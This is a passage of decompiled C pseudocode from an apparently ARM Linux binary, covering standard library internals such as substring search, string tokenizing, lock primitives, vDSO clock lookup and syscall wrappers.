            uVar18 = (uint)pbVar7 | uVar18 << 8;
            pbVar7 = (byte *)0x1;
          }
          pbVar5 = pbVar19 + 1;
        } while (bVar21 && uVar18 != uVar17);
      }
    }
    if (pbVar7 != (byte *)0x0) {
      pbVar7 = pbVar19 + -3;
    }
    return pbVar7;
  }
  uVar18 = 0xffffffff;
  auStack_48[0] = 0;
  auStack_48[1] = 0;
  auStack_48[2] = 0;
  auStack_48[3] = 0;
  auStack_48[4] = 0;
  auStack_48[5] = 0;
  auStack_48[6] = 0;
  auStack_48[7] = 0;
  if ((byte)*param_2 == 0) {
    uVar17 = 0;
  }
  else {
    uVar17 = 0;
    uVar12 = (uint)(byte)*param_2;
    do {
      if (pbVar5[uVar17] == 0) {
        return (byte *)0x0;
      }
      uVar15 = (uint)*(byte *)((int)param_2 + uVar17 + 1);
      uVar17 = uVar17 + 1;
      local_448[uVar12] = uVar17;
      auStack_48[uVar12 >> 5] = auStack_48[uVar12 >> 5] | 1 << (uVar12 & 0x1f);
      uVar12 = uVar15;
    } while (uVar15 != 0);
    iStack_45c = 1;
    if (1 < uVar17) {
      uVar18 = 0xffffffff;
      uVar15 = 0;
      uVar12 = 1;
      iVar11 = 1;
      do {
        bVar4 = *(byte *)((int)param_2 + iVar11 + uVar18);
        if (bVar4 == *(byte *)((int)param_2 + uVar12)) {
          if (iVar11 == iStack_45c) {
            uVar15 = iStack_45c + uVar15;
            iVar11 = 1;
          }
          else {
            iVar11 = iVar11 + 1;
          }
        }
        else {
          if (*(byte *)((int)param_2 + uVar12) < bVar4) {
            iStack_45c = uVar12 - uVar18;
          }
          else {
            iStack_45c = 1;
            uVar12 = uVar15 + 1;
            uVar18 = uVar15;
          }
          uVar15 = uVar12;
          iVar11 = 1;
        }
        uVar12 = iVar11 + uVar15;
      } while (uVar12 < uVar17);
      uVar16 = 0xffffffff;
      iVar20 = 1;
      iVar11 = 1;
      uVar15 = 0;
      uVar12 = 1;
      do {
        bVar4 = *(byte *)((int)param_2 + iVar11 + uVar16);
        if (bVar4 == *(byte *)((int)param_2 + uVar12)) {
          if (iVar11 == iVar20) {
            iVar11 = 1;
            uVar12 = iVar20 + uVar15;
          }
          else {
            iVar11 = iVar11 + 1;
            uVar12 = uVar15;
          }
        }
        else if (bVar4 < *(byte *)((int)param_2 + uVar12)) {
          iVar20 = uVar12 - uVar16;
          iVar11 = 1;
        }
        else {
          uVar12 = uVar15 + 1;
          iVar11 = 1;
          iVar20 = 1;
          uVar16 = uVar15;
        }
        uVar13 = iVar11 + uVar12;
        uVar15 = uVar12;
        uVar12 = uVar13;
      } while (uVar13 < uVar17);
      goto LAB_000629ec;
    }
  }
  iStack_45c = 1;
  uVar16 = 0xffffffff;
  iVar20 = 1;
LAB_000629ec:
  if (uVar18 + 1 < uVar16 + 1) {
    iStack_45c = iVar20;
    uVar18 = uVar16;
  }
  uVar15 = uVar18 + 1;
  puVar6 = param_2;
  uVar12 = uVar15;
  if (uVar18 != 0xffffffff) {
    do {
      if ((byte)*puVar6 != *(byte *)((int)puVar6 + iStack_45c)) {
        uVar12 = uVar17 + ~uVar18;
        if (uVar17 + ~uVar18 < uVar18) {
          uVar12 = uVar18;
        }
        iStack_45c = uVar12 + 1;
        uVar12 = 0;
        goto LAB_00062a5c;
      }
      uVar12 = uVar12 - 1;
      puVar6 = (uint *)((int)puVar6 + 1);
    } while (uVar12 != 0);
  }
  uVar12 = uVar17 - iStack_45c;
LAB_00062a5c:
  uVar16 = 0;
  pbVar7 = pbVar5;
  pbVar19 = pbVar5;
  if (uVar17 == 0) goto LAB_00062af0;
LAB_00062a8c:
  do {
    pbVar7 = (byte *)FUN_0006166c(pbVar19,uVar17 | 0x3f);
    if (pbVar7 == (byte *)0x0) {
      pbVar7 = pbVar19 + (uVar17 | 0x3f);
    }
    else if ((uint)((int)pbVar7 - (int)pbVar5) < uVar17) {
      return (byte *)0x0;
    }
LAB_00062af0:
    do {
      while (uVar8 = (uint)pbVar5[uVar17 - 1], uVar13 = uVar17, pbVar19 = pbVar7,
            (auStack_48[(uVar8 << 0x18) >> 0x1d] >> (uVar8 & 0x1f) & 1) == 0) {
LAB_00062adc:
        uVar16 = 0;
        pbVar5 = pbVar5 + uVar13;
        if ((uint)((int)pbVar7 - (int)pbVar5) < uVar17) goto LAB_00062a8c;
      }
      if (uVar17 != local_448[uVar8]) {
        uVar8 = uVar17 - local_448[uVar8];
        uVar13 = uVar16;
        if (uVar16 < uVar8) {
          uVar13 = uVar8;
        }
        goto LAB_00062adc;
      }
      uVar13 = uVar16;
      if (uVar16 < uVar15) {
        uVar13 = uVar15;
      }
      bVar4 = *(byte *)((int)param_2 + uVar13);
      while (uVar8 = uVar18, bVar4 != 0) {
        if (bVar4 != pbVar5[uVar13]) {
          uVar13 = uVar13 - uVar18;
          goto LAB_00062adc;
        }
        iVar11 = uVar13 + 1;
        uVar13 = uVar13 + 1;
        bVar4 = *(byte *)((int)param_2 + iVar11);
      }
      do {
        if (uVar8 + 1 <= uVar16) {
          return pbVar5;
        }
        pbVar14 = pbVar5 + uVar8;
        pbVar1 = (byte *)((int)param_2 + uVar8);
        uVar8 = uVar8 - 1;
      } while (*pbVar1 == *pbVar14);
      pbVar5 = pbVar5 + iStack_45c;
      uVar16 = uVar12;
    } while (uVar17 <= (uint)((int)pbVar7 - (int)pbVar5));
  } while( true );
}


// ---------------------------------------------------------
// Function: FUN_00062c48 @ 00062c48
// ---------------------------------------------------------

byte * FUN_00062c48(byte *param_1,byte *param_2,undefined4 param_3,uint param_4)

{
  byte bVar1;
  byte *pbVar2;
  uint uVar3;
  byte *pbVar4;
  uint uVar5;
  uint local_38 [8];
  
  if ((param_1 == (byte *)0x0) && (param_1 = DAT_00087228, DAT_00087228 == (byte *)0x0)) {
    return (byte *)0x0;
  }
  uVar3 = (uint)*param_2;
  local_38[0] = 0;
  local_38[1] = 0;
  local_38[2] = 0;
  local_38[3] = 0;
  local_38[4] = 0;
  local_38[5] = 0;
  local_38[6] = 0;
  local_38[7] = 0;
  if (uVar3 == 0) {
    if (*param_1 == 0) {
      DAT_00087228 = (byte *)0x0;
      return (byte *)0x0;
    }
  }
  else {
    if (param_2[1] == 0) {
      param_1 = param_1 + -1;
      do {
        param_1 = param_1 + 1;
      } while (*param_1 == uVar3);
    }
    else {
      pbVar4 = param_2 + 1;
      uVar5 = uVar3;
      do {
        bVar1 = *pbVar4;
        local_38[uVar5 >> 5] = local_38[uVar5 >> 5] | 1 << (uVar5 & 0x1f);
        pbVar4 = pbVar4 + 1;
        uVar5 = (uint)bVar1;
      } while (bVar1 != 0);
      bVar1 = *param_1;
      param_4 = 0;
      while ((bVar1 != 0 && (param_4 = local_38[bVar1 >> 5], (param_4 >> (bVar1 & 0x1f) & 1) != 0)))
      {
        param_1 = param_1 + 1;
        bVar1 = *param_1;
      }
    }
    uVar5 = (uint)*param_1;
    if (uVar5 == 0) {
      DAT_00087228 = (byte *)0x0;
      return (byte *)0x0;
    }
    if (uVar3 != 0) {
      param_4 = (uint)param_2[1];
    }
    if (uVar3 != 0 && param_4 != 0) {
      local_38[0] = 0;
      local_38[1] = 0;
      local_38[2] = 0;
      local_38[3] = 0;
      local_38[4] = 0;
      local_38[5] = 0;
      local_38[6] = 0;
      local_38[7] = 0;
      pbVar4 = param_2 + 1;
      do {
        bVar1 = *pbVar4;
        local_38[uVar3 >> 5] = local_38[uVar3 >> 5] | 1 << (uVar3 & 0x1f);
        pbVar2 = param_1;
        uVar3 = (uint)bVar1;
        pbVar4 = pbVar4 + 1;
      } while (bVar1 != 0);
      do {
        if ((local_38[uVar5 >> 5] >> (uVar5 & 0x1f) & 1) != 0) break;
        pbVar2 = pbVar2 + 1;
        uVar5 = (uint)*pbVar2;
      } while (uVar5 != 0);
      bVar1 = *pbVar2;
      goto joined_r0x00062e04;
    }
  }
  pbVar2 = (byte *)FUN_00061dfc();
  bVar1 = *pbVar2;
joined_r0x00062e04:
  if (bVar1 == 0) {
    DAT_00087228 = (byte *)0x0;
    return param_1;
  }
  DAT_00087228 = pbVar2 + 1;
  *pbVar2 = 0;
  return param_1;
}


// ---------------------------------------------------------
// Function: FUN_00062e24 @ 00062e24
// ---------------------------------------------------------

void FUN_00062e24(uint *param_1)

{
  bool bVar1;
  uint uVar2;
  uint uVar3;
  int iVar4;
  
  iVar4 = (int)DAT_000873ab;
  if (iVar4 == 0) {
    return;
  }
  DataMemoryBarrier(0xb);
  do {
    uVar2 = *param_1;
    if (uVar2 != 0) goto LAB_00062e64;
    bVar1 = (bool)hasExclusiveAccess(param_1);
  } while (!bVar1);
  *param_1 = 0x80000001;
  uVar2 = 0;
LAB_00062e64:
  DataMemoryBarrier(0xb);
  if (iVar4 == -1 || iVar4 + 1 < 0 != SCARRY4(iVar4,1)) {
    DAT_000873ab = '\0';
  }
  if (uVar2 != 0) {
    iVar4 = 0;
    do {
      DataMemoryBarrier(0xb);
      uVar3 = uVar2;
      if ((int)uVar2 < 0) {
        uVar3 = uVar2 + 0x7fffffff;
      }
      while (uVar2 = *param_1, uVar2 == uVar3) {
        bVar1 = (bool)hasExclusiveAccess(param_1);
        if (bVar1) {
          *param_1 = uVar3 + 0x80000001;
          DataMemoryBarrier(0xb);
          return;
        }
      }
      iVar4 = iVar4 + 1;
      DataMemoryBarrier(0xb);
    } while (iVar4 != 10);
    DataMemoryBarrier(0xb);
    do {
      uVar2 = *param_1;
      bVar1 = (bool)hasExclusiveAccess(param_1);
    } while (!bVar1);
    *param_1 = uVar2 + 1;
    DataMemoryBarrier(0xb);
    uVar2 = uVar2 + 1;
    do {
      if (uVar2 == 0xffffffff || (int)(uVar2 + 1) < 0 != SCARRY4(uVar2,1)) {
        software_interrupt(0);
        if (param_1 == (uint *)0xffffffda) {
          software_interrupt(0);
        }
        uVar2 = uVar2 + 0x7fffffff;
      }
      DataMemoryBarrier(0xb);
      while (*param_1 == uVar2) {
        bVar1 = (bool)hasExclusiveAccess(param_1);
        if (bVar1) {
          *param_1 = uVar2 | 0x80000000;
          DataMemoryBarrier(0xb);
          return;
        }
      }
      DataMemoryBarrier(0xb);
      uVar2 = *param_1;
    } while( true );
  }
  return;
}


// ---------------------------------------------------------
// Function: FUN_00062f54 @ 00062f54
// ---------------------------------------------------------

undefined8 FUN_00062f54(int *param_1,int param_2)

{
  bool bVar1;
  int iVar2;
  
  iVar2 = *param_1;
  if (iVar2 == -1 || iVar2 + 1 < 0 != SCARRY4(iVar2,1)) {
    DataMemoryBarrier(0xb);
    do {
      iVar2 = *param_1;
      param_2 = iVar2 + 0x7fffffff;
      bVar1 = (bool)hasExclusiveAccess(param_1);
    } while (!bVar1);
    *param_1 = param_2;
    DataMemoryBarrier(0xb);
    if (iVar2 != -0x7fffffff) {
      software_interrupt(0);
      if (param_1 == (int *)0xffffffda) {
        software_interrupt(0);
        return 0x1ffffffda;
      }
      return CONCAT44(0x81,param_1);
    }
  }
  return CONCAT44(param_2,iVar2);
}


// ---------------------------------------------------------
// Function: FUN_00062fbc @ 00062fbc
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x00063058) */
/* WARNING: Removing unreachable block (ram,0x0006300c) */

undefined8 FUN_00062fbc(void)

{
  bool bVar1;
  undefined8 uVar2;
  uint uVar3;
  undefined4 uVar4;
  int iVar5;
  
  uVar3 = DAT_00087310;
  uVar2 = CONCAT44(DAT_00087314,DAT_00087310);
  DataMemoryBarrier(0xb);
  iVar5 = (DAT_00087310 & 0x7fffffff) - 1;
  if (iVar5 != 0) {
    iVar5 = DAT_00087310 - 1;
  }
  DAT_00087310 = (DAT_00087310 & 0x7fffffff) + 0x80000001;
  if (DAT_00087310 != 0) {
    DAT_00087310 = iVar5;
  }
  do {
    bVar1 = (bool)hasExclusiveAccess(0x87310);
  } while (!bVar1);
  DataMemoryBarrier(0xb);
  if ((DAT_00087310 == 0) && (((int)uVar3 < 0 || (DAT_00087314 != 0)))) {
    uVar4 = 0x81;
    if (DAT_00087318 == 0x80) {
      uVar4 = 1;
    }
    software_interrupt(0);
    return CONCAT44(uVar4,&DAT_00087310);
  }
  return uVar2;
}


// ---------------------------------------------------------
// Function: FUN_0006306c @ 0006306c
// ---------------------------------------------------------

int FUN_0006306c(void)

{
  int iVar1;
  uint uVar2;
  int iVar3;
  int iVar4;
  uint uVar5;
  bool bVar6;
  uint local_18;
  int iStack_14;
  int local_10;
  
  iVar3 = FUN_000630ec(2,&local_18);
  iVar4 = -1;
  if (iVar3 == 0) {
    if (0 < (int)(iStack_14 + (uint)(0x863 < local_18)) ==
        SBORROW4(-iStack_14,(uint)(0x863 < local_18))) {
      uVar5 = (uint)((ulonglong)local_18 * 1000000);
      uVar2 = local_10 / 1000;
      iVar1 = -(iStack_14 * 1000000 + (int)((ulonglong)local_18 * 1000000 >> 0x20) +
               (uint)(0x7fffffff < uVar5));
      bVar6 = 0x7fffffff - uVar5 < uVar2;
      iVar3 = (int)uVar2 >> 0x1f;
      if ((int)(iVar1 - (iVar3 + (uint)bVar6)) < 0 ==
          (SBORROW4(iVar1,iVar3) != SBORROW4(iVar1 - iVar3,(uint)bVar6))) {
        iVar4 = uVar2 + uVar5;
      }
    }
  }
  return iVar4;
}


// ---------------------------------------------------------
// Function: FUN_000630ec @ 000630ec
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x0006316c) */
/* WARNING: Removing unreachable block (ram,0x00063164) */
/* WARNING: Removing unreachable block (ram,0x000631c8) */

uint FUN_000630ec(uint param_1,undefined4 param_2)

{
  int iVar1;
  int iVar2;
  
  if (DAT_00083bfc != (code *)0x0) {
    iVar1 = (*DAT_00083bfc)(param_1,param_2);
    if (iVar1 == 0) {
      return 0;
    }
    if (iVar1 == -0x16) {
      iVar1 = 0x16;
      iVar2 = coproc_movefrom_User_R_Thread_and_Process_ID();
      goto LAB_000631b8;
    }
  }
  software_interrupt(0);
  if (param_1 == 0xffffffda) {
    software_interrupt(0);
    iVar1 = 0x26;
    iVar2 = coproc_movefrom_User_R_Thread_and_Process_ID();
  }
  else {
    if (param_1 < 0xfffff001) {
      return param_1;
    }
    iVar1 = -param_1;
    iVar2 = coproc_movefrom_User_R_Thread_and_Process_ID();
  }
LAB_000631b8:
  *(int *)(iVar2 + -0x5c) = iVar1;
  return 0xffffffff;
}


// ---------------------------------------------------------
// Function: FUN_000631e0 @ 000631e0
// ---------------------------------------------------------

undefined4 FUN_000631e0(undefined4 param_1,undefined4 param_2)

{
  bool bVar1;
  code *pcVar2;
  int iVar3;
  code *UNRECOVERED_JUMPTABLE;
  int iVar4;
  undefined4 uVar5;
  
  UNRECOVERED_JUMPTABLE = (code *)FUN_00063344("__vdso_clock_gettime64");
  if (UNRECOVERED_JUMPTABLE == (code *)0x0) {
    iVar4 = FUN_00063344("__vdso_clock_gettime");
    if (iVar4 == 0) {
      UNRECOVERED_JUMPTABLE = (code *)0x0;
    }
    else {
      DataMemoryBarrier(0xb);
      do {
        iVar3 = DAT_0008722c;
        if (DAT_0008722c != 0) break;
        bVar1 = (bool)hasExclusiveAccess(0x8722c);
        iVar3 = iVar4;
      } while (!bVar1);
      DAT_0008722c = iVar3;
      DataMemoryBarrier(0xb);
      UNRECOVERED_JUMPTABLE = (code *)0x632bc;
    }
  }
  iVar4 = FUN_00063344("__vdso_clock_gettime");
  if (iVar4 == 0) {
    UNRECOVERED_JUMPTABLE = (code *)0x0;
  }
  DataMemoryBarrier(0xb);
  do {
    pcVar2 = DAT_00083bfc;
    if (DAT_00083bfc != FUN_000631e0) break;
    bVar1 = (bool)hasExclusiveAccess(0x83bfc);
    pcVar2 = UNRECOVERED_JUMPTABLE;
  } while (!bVar1);
  DAT_00083bfc = pcVar2;
  DataMemoryBarrier(0xb);
  if (UNRECOVERED_JUMPTABLE == (code *)0x0) {
    return 0xffffffda;
  }
                    /* WARNING: Could not recover jumptable at 0x000632b0. Too many branches */
                    /* WARNING: Treating indirect jump as call */
  uVar5 = (*UNRECOVERED_JUMPTABLE)(param_1,param_2);
  return uVar5;
}


// ---------------------------------------------------------
// Function: FUN_00063344 @ 00063344
// ---------------------------------------------------------

int FUN_00063344(char *param_1)

{
  ushort uVar1;
  int iVar2;
  int iVar3;
  uint uVar4;
  int iVar5;
  char *pcVar6;
  char *pcVar7;
  char cVar8;
  int iVar9;
  int *piVar10;
  int iVar11;
  uint unaff_r6;
  int iVar12;
  int *piVar13;
  int iVar14;
  int iVar15;
  char cVar16;
  int iVar17;
  int iVar18;
  int iVar19;
  bool bVar20;
  
  iVar2 = 0;
  iVar3 = *DAT_000873b0;
  while( true ) {
    if (iVar3 == 0) {
      return 0;
    }
    if (iVar3 == 0x21) break;
    iVar2 = iVar2 + 2;
    iVar3 = DAT_000873b0[iVar2];
  }
  iVar2 = DAT_000873b0[iVar2 + 1];
  if (iVar2 != 0) {
    unaff_r6 = (uint)*(ushort *)(iVar2 + 0x2c);
  }
  if (iVar2 == 0 || unaff_r6 == 0) {
    return 0;
  }
  piVar13 = (int *)0x0;
  piVar10 = (int *)(*(int *)(iVar2 + 0x1c) + iVar2 + 4);
  iVar3 = -1;
  do {
    iVar9 = piVar10[-1];
    if (iVar9 == 2) {
      piVar13 = (int *)(iVar2 + *piVar10);
    }
    else if (iVar9 == 1) {
      iVar3 = (*piVar10 + iVar2) - piVar10[1];
    }
    piVar10 = (int *)((int)piVar10 + (uint)*(ushort *)(iVar2 + 0x2a));
    unaff_r6 = unaff_r6 - 1;
  } while (unaff_r6 != 0);
  if (piVar13 == (int *)0x0) {
    return 0;
  }
  if (iVar3 != -1) {
    iVar9 = *piVar13;
  }
  if (iVar3 == -1 || iVar9 == 0) {
    return 0;
  }
  piVar13 = piVar13 + 1;
  iVar12 = 0;
  iVar19 = 0;
  iVar2 = 0;
  iVar5 = 0;
  iVar17 = 0;
  do {
    iVar14 = *piVar13 + iVar3;
    iVar11 = iVar2;
    iVar15 = iVar5;
    iVar18 = iVar17;
    if (iVar9 < 6) {
      iVar11 = iVar14;
      if ((iVar9 != 4) && (iVar11 = iVar2, iVar9 == 5)) {
        iVar19 = iVar14;
      }
    }
    else {
      iVar15 = iVar14;
      if (((iVar9 != 6) && (iVar15 = iVar5, iVar18 = iVar14, iVar9 != 0x6ffffff0)) &&
         (iVar18 = iVar17, iVar9 == 0x6ffffffc)) {
        iVar12 = iVar14;
      }
    }
    iVar9 = piVar13[1];
    piVar13 = piVar13 + 2;
    iVar2 = iVar11;
    iVar5 = iVar15;
    iVar17 = iVar18;
  } while (iVar9 != 0);
  if (iVar19 == 0) {
    return 0;
  }
  if (iVar15 == 0 || iVar11 == 0) {
    return 0;
  }
  if (iVar12 == 0) {
    iVar18 = 0;
  }
  if (*(int *)(iVar11 + 4) == 0) {
    return 0;
  }
  iVar2 = 0;
LAB_00063514:
  iVar9 = iVar15 + iVar2 * 0x10;
  if ((1 << (*(byte *)(iVar9 + 0xc) & 0xf) & 0x27U) != 0) {
    uVar4 = (uint)(*(byte *)(iVar9 + 0xc) >> 4);
    bVar20 = (1 << uVar4 & 0x406U) != 0;
    if (bVar20) {
      uVar4 = (uint)*(ushort *)(iVar9 + 0xe);
    }
    if (bVar20 && uVar4 != 0) {
      iVar5 = *(int *)(iVar15 + iVar2 * 0x10);
      cVar8 = *param_1;
      cVar16 = *(char *)(iVar19 + iVar5);
      if ((cVar8 != '\0') && (cVar8 == cVar16)) {
        pcVar6 = param_1 + 1;
        pcVar7 = (char *)(iVar19 + 1 + iVar5);
        do {
          cVar8 = *pcVar6;
          cVar16 = *pcVar7;
          if (cVar8 == '\0') break;
          pcVar6 = pcVar6 + 1;
          pcVar7 = pcVar7 + 1;
        } while (cVar8 == cVar16);
      }
      if (cVar8 == cVar16) {
        if (iVar18 == 0) goto LAB_00063628;
        uVar1 = *(ushort *)(iVar12 + 2);
        iVar5 = iVar12;
        while( true ) {
          if (((uVar1 & 1) == 0) &&
             (((*(ushort *)(iVar5 + 4) ^ *(ushort *)(iVar18 + iVar2 * 2)) & 0x7fff) == 0)) {
            iVar5 = *(int *)(iVar5 + *(int *)(iVar5 + 0xc));
            cVar8 = *(char *)(iVar19 + iVar5);
            if (cVar8 != 'L') {
              cVar16 = 'L';
              goto LAB_000634f8;
            }
            pcVar7 = "LINUX_2.6";
            pcVar6 = (char *)(iVar19 + 1 + iVar5);
            goto LAB_0006360c;
          }
          if (*(int *)(iVar5 + 0x10) == 0) break;
          iVar5 = iVar5 + *(int *)(iVar5 + 0x10);
          uVar1 = *(ushort *)(iVar5 + 2);
        }
      }
    }
  }
  goto LAB_00063504;
  while (pcVar6 = pcVar6 + 1, cVar16 == cVar8) {
LAB_0006360c:
    pcVar7 = pcVar7 + 1;
    cVar16 = *pcVar7;
    cVar8 = *pcVar6;
    if (cVar16 == '\0') break;
  }
LAB_000634f8:
  if (cVar16 == cVar8) {
LAB_00063628:
    return *(int *)(iVar9 + 4) + iVar3;
  }
LAB_00063504:
  iVar2 = iVar2 + 1;
  if (iVar2 == *(int *)(iVar11 + 4)) {
    return 0;
  }
  goto LAB_00063514;
}


// ---------------------------------------------------------
// Function: FUN_0006363c @ 0006363c
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x000636ac) */

undefined8 FUN_0006363c(uint param_1,undefined1 *param_2,uint param_3,uint *param_4)

{
  undefined1 *puVar1;
  undefined1 *puVar2;
  undefined1 local_38 [24];
  
  if (param_2 + (0x7fffffff < param_1) == (undefined1 *)0x0) {
    software_interrupt(0);
    puVar1 = local_38;
    puVar2 = local_38;
    if ((param_4 != (uint *)0x0) &&
       (puVar1 = local_38, puVar2 = local_38, &stack0x00000000 == (undefined1 *)0x34)) {
      *param_4 = param_1;
      param_4[1] = (uint)param_2;
      param_4[2] = param_3;
      puVar1 = local_38;
      puVar2 = param_2;
    }
  }
  else {
    software_interrupt(0);
    puVar1 = (undefined1 *)0;
    puVar2 = (undefined1 *)0x0;
  }
  if (0xfffff000 < puVar1) {
    puVar2 = (undefined1 *)coproc_movefrom_User_R_Thread_and_Process_ID();
    *(int *)(puVar2 + -0x5c) = -(int)puVar1;
    puVar1 = (undefined1 *)0xffffffff;
  }
  return CONCAT44(puVar2,puVar1);
}


// ---------------------------------------------------------
// Function: FUN_00063720 @ 00063720
// ---------------------------------------------------------

undefined8 FUN_00063720(void)

{
  undefined8 local_18 [2];
  
  FUN_000630ec(0,local_18);
  return local_18[0];
}


// ---------------------------------------------------------
// Function: FUN_0006375c @ 0006375c
// ---------------------------------------------------------

uint FUN_0006375c(uint param_1)

{
  int iVar1;
  
  software_interrupt(0);
  if (param_1 < 0xfffff001) {
    return param_1;
  }
  iVar1 = coproc_movefrom_User_R_Thread_and_Process_ID();
  *(uint *)(iVar1 + -0x5c) = -param_1;
  return 0xffffffff;
}


// ---------------------------------------------------------
// Function: FUN_00063784 @ 00063784
// ---------------------------------------------------------

void FUN_00063784(uint param_1)

{
  uint uVar1;
  int iVar2;
  
  software_interrupt(0);
  uVar1 = param_1 + 4;
  if (param_1 + 4 != 0) {
    uVar1 = param_1;
  }
  if (uVar1 < 0xfffff001) {
    return;
  }
  iVar2 = coproc_movefrom_User_R_Thread_and_Process_ID();
  *(uint *)(iVar2 + -0x5c) = -uVar1;
  return;
}


// ---------------------------------------------------------
// Function: FUN_000637c8 @ 000637c8
// ---------------------------------------------------------

void FUN_000637c8(uint param_1)

{
  int iVar1;
  
  do {
    software_interrupt(0);
  } while (param_1 == 0xfffffff0);
  if (param_1 < 0xfffff001) {
    return;
  }
  iVar1 = coproc_movefrom_User_R_Thread_and_Process_ID();
  *(uint *)(iVar1 + -0x5c) = -param_1;
  return;
}


// ---------------------------------------------------------
// Function: FUN_000637fc @ 000637fc
// ---------------------------------------------------------

void FUN_000637fc(char *param_1)

{
  uint uVar1;
  int iVar2;
  undefined4 uVar3;
  int iVar4;
  char *pcVar5;
  
  uVar1 = 8;
  uVar3 = 0x1001;
  if (param_1 == (char *)0x0) {
    uVar1 = 0x1007;
    uVar3 = 0x1000;
  }
  pcVar5 = &stack0xfffffff0 + -(uVar1 & 0xfffffff8);
  if (param_1 == (char *)0x0) {
    param_1 = pcVar5;
  }
  software_interrupt(0);
  if (param_1 < (char *)0xfffff001) {
    if ((int)param_1 < 0) {
      return;
    }
    if ((param_1 != (char *)0x0) && (*param_1 == '/')) {
      if (param_1 != pcVar5) {
        return;
      }
      FUN_00062104(pcVar5,uVar3);
      return;
    }
    iVar2 = 2;
    iVar4 = coproc_movefrom_User_R_Thread_and_Process_ID();
  }
  else {
    iVar2 = -(int)param_1;
    iVar4 = coproc_movefrom_User_R_Thread_and_Process_ID();
  }
  *(int *)(iVar4 + -0x5c) = iVar2;
  return;
}


// ---------------------------------------------------------
// Function: FUN_0006388c @ 0006388c
// ---------------------------------------------------------

void FUN_0006388c(void)

{
  software_interrupt(0);
  return;
}


// ---------------------------------------------------------
// Function: FUN_0006389c @ 0006389c
// ---------------------------------------------------------

void FUN_0006389c(int param_1)

{
  char cVar1;
  int iVar2;
  undefined1 auStack_18e [65];
  char local_14d [325];
  
  software_interrupt(0);
  if (auStack_18e < (undefined1 *)0xfffff001) {
    if (auStack_18e == (undefined1 *)0x0) {
      iVar2 = 0;
      do {
        cVar1 = local_14d[iVar2];
        *(char *)(param_1 + iVar2) = cVar1;
        if (cVar1 == '\0') {
          if (iVar2 != 0x41) {
            return;
          }
          break;
        }
        iVar2 = iVar2 + 1;
      } while (iVar2 != 0x41);
      *(undefined1 *)(param_1 + 0x40) = 0;
    }
  }
  else {
    iVar2 = coproc_movefrom_User_R_Thread_and_Process_ID();
    *(int *)(iVar2 + -0x5c) = -(int)auStack_18e;
  }
  return;
}


// ---------------------------------------------------------
// Function: FUN_00063918 @ 00063918
// ---------------------------------------------------------

void FUN_00063918(void)

{
  software_interrupt(0);
  return;
}


// ---------------------------------------------------------
// Function: FUN_00063928 @ 00063928
// ---------------------------------------------------------

void FUN_00063928(void)

{
  software_interrupt(0);
  return;
}


// ---------------------------------------------------------
// Function: FUN_00063938 @ 00063938
// ---------------------------------------------------------

undefined8 FUN_00063938(uint param_1)

{
  int iVar1;
  undefined4 local_18;
  undefined4 local_14;
  
  software_interrupt(0);
  if (param_1 < 0xfffff001) {
    if (param_1 != 0) {
      local_14 = 0xffffffff;
      local_18 = 0xffffffff;
    }
  }
  else {
    iVar1 = coproc_movefrom_User_R_Thread_and_Process_ID();
    *(uint *)(iVar1 + -0x5c) = -param_1;
    local_14 = 0xffffffff;
    local_18 = 0xffffffff;
  }
  return CONCAT44(local_14,local_18);
}


// ---------------------------------------------------------
// Function: FUN_00063994 @ 00063994
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x000639b4) */

void FUN_00063994(void)

{
  software_interrupt(0);
  return;
}


// ---------------------------------------------------------
// Function: FUN_000639c4 @ 000639c4
// ---------------------------------------------------------

uint FUN_000639c4(uint param_1)

{
  int iVar1;
  
  software_interrupt(0);
  if (param_1 < 0xfffff001) {
    return param_1;
  }
  iVar1 = coproc_movefrom_User_R_Thread_and_Process_ID();
  *(uint *)(iVar1 + -0x5c) = -param_1;
  return 0xffffffff;
}


// ---------------------------------------------------------
// Function: FUN_000639f8 @ 000639f8
// ---------------------------------------------------------

uint FUN_000639f8(uint param_1)

{
  int iVar1;
  
  software_interrupt(0);
  if (param_1 < 0xfffff001) {
    return param_1;
  }
  iVar1 = coproc_movefrom_User_R_Thread_and_Process_ID();
  *(uint *)(iVar1 + -0x5c) = -param_1;
  return 0xffffffff;
}


// ---------------------------------------------------------
// Function: FUN_00063a28 @ 00063a28
// ---------------------------------------------------------

void FUN_00063a28(uint param_1)

{
  int iVar1;
  
  software_interrupt(0);
  if (param_1 < 0xfffff001) {
    return;
  }
  iVar1 = coproc_movefrom_User_R_Thread_and_Process_ID();
  *(uint *)(iVar1 + -0x5c) = -param_1;
  return;
}


// ---------------------------------------------------------
// Function: FUN_00063a4c @ 00063a4c
// ---------------------------------------------------------

void FUN_00063a4c(undefined4 param_1)

{
  undefined4 local_18;
  undefined4 uStack_14;
  undefined4 local_10;
  
  uStack_14 = 0;
  local_10 = 0;
  local_18 = param_1;
  FUN_0006363c(param_1,0,0,&local_18);
  return;
}


// ---------------------------------------------------------
// Function: FUN_00063a74 @ 00063a74
// ---------------------------------------------------------

void FUN_00063a74(uint param_1)

{
  int iVar1;
  
  software_interrupt(0);
  if (param_1 < 0xfffff001) {
    return;
  }
  iVar1 = coproc_movefrom_User_R_Thread_and_Process_ID();
  *(uint *)(iVar1 + -0x5c) = -param_1;
  return;
}


// ---------------------------------------------------------
// Function: FUN_00063a98 @ 00063a98
// ---------------------------------------------------------

void FUN_00063a98(uint param_1)

{
  uint local_18 [4];
  
  local_18[0] = param_1 / 1000000;
  local_18[2] = (param_1 % 1000000) * 1000;
  local_18[1] = 0;
  FUN_0006363c(local_18[0],0,local_18[2],local_18);
  return;
}


// ---------------------------------------------------------
// Function: FUN_00063ae8 @ 00063ae8
// ---------------------------------------------------------

uint FUN_00063ae8(uint param_1)

{
  int iVar1;
  
  software_interrupt(0);
  if (param_1 < 0xfffff001) {
    return param_1;
  }
  iVar1 = coproc_movefrom_User_R_Thread_and_Process_ID();
  *(uint *)(iVar1 + -0x5c) = -param_1;
  return 0xffffffff;
}


// ---------------------------------------------------------
// Function: FUN_00063b1c @ 00063b1c
// ---------------------------------------------------------

undefined4 FUN_00063b1c(undefined4 param_1)

{
  return param_1;
}


